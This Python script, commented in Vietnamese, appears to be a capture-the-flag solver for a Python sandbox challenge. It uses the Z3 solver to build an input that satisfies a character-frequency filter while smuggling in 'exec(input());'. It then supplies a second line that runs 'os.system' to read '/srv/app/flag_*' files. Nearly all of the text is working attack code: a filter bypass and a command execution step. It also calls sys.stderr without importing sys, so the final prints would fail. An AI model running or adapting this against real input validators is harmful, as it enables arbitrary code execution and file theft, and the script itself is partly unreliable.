from z3 import *
from collections import Counter

# Tập ký tự mục tiêu: 16 ký tự (N=16, tổng độ dài 65535 < 100000)
# e, x, c, (, i, n, p, u, t, ), T, r, +, ;, =, 1
chars = ['e','x','c','(','i','n','p','u','t',')','T','r','+',';','=','1']
N = len(chars)
targets_exact = [1 << i for i in range(N)]  # [1,2,4,...,32768]

# Khai báo biến Z3
G_x, G_c, G_i, G_n, G_p, G_t = Ints('G_x G_c G_i G_n G_p G_t')
A, B = Ints('A B')
X, C, I, N_, P, T_ = Ints('X C I N_ P T_')  # Số lần dùng biến trong biểu thức

# Ràng buộc không âm
constraints = [G_x >= 0, G_c >= 0, G_i >= 0, G_n >= 0, G_p >= 0, G_t >= 0,
               A >= 0, B >= 0, X >= 0, C >= 0, I >= 0, N_ >= 0, P >= 0, T_ >= 0]

# Biểu thức tần số cho từng ký tự
freq = {
    'e': 2 + B,
    'x': 1 + G_x + X,
    'c': 1 + G_c + C,
    '(': 2 + A,
    'i': 1 + G_i + I,
    'n': 1 + G_n + N_,
    'p': 1 + G_p + P,
    'u': 1 + B,
    't': 1 + G_t + T_,
    ')': 2 + A,
    'T': B,
    'r': B,
    '+': A + B + X + C + I + N_ + P + T_ - 1,
    ';': G_x + G_c + G_i + G_n + G_p + G_t + 1,
    '=': G_x + G_c + G_i + G_n + G_p + G_t,
    '1': G_x + G_c + G_i + G_n + G_p + G_t + A
}

# Tổng độ dài phải đúng bằng 2^N - 1
total = sum(freq.values())
constraints.append(total == (1 << N) - 1)

# Danh sách tần số phải là hoán vị của targets_exact
freq_vars = [freq[c] for c in chars]
targets = [IntVal(t) for t in targets_exact]
constraints.append(Distinct(freq_vars))
for f in freq_vars:
    constraints.append(Or([f == t for t in targets]))

# Giải
solver = Solver()
solver.add(constraints)
if solver.check() == sat:
    model = solver.model()
    # Trích xuất giá trị
    G = {v: model[v].as_long() for v in [G_x, G_c, G_i, G_n, G_p, G_t]}
    A_val = model[A].as_long()
    B_val = model[B].as_long()
    vars_bi = {v: model[v].as_long() for v in [X, C, I, N_, P, T_]}

    # Sinh payload
    # Phần gán
    assigns = []
    for var, count in zip(['x','c','i','n','p','t'], [G_x, G_c, G_i, G_n, G_p, G_t]):
        assigns.extend([f"{var}=1;"] * model[count].as_long())
    # Phần core
    core = "exec(input());"
    # Phần biểu thức
    terms = ['(1)'] * A_val + ['True'] * B_val
    for var, sym in zip(['x','c','i','n','p','t'], [X, C, I, N_, P, T_]):
        terms.extend([var] * model[sym].as_long())
    # Nối bằng dấu +
    expr = '+'.join(terms)
    payload = ''.join(assigns) + core + expr

    # Kiểm tra
    cnt = Counter(payload)
    assert len(cnt) == N
    assert sorted(cnt.values()) == targets_exact
    assert all("~" >= i not in "#'\" \t\n\r\x0c\x0b" for i in payload)

    print(payload)
    print(f"Length: {len(payload)}", file=sys.stderr)
    print("Second line: import os; os.system('cat /srv/app/flag_*')", file=sys.stderr)
else:
    print("Không tìm được nghiệm. Thử tăng N hoặc điều chỉnh cấu trúc.")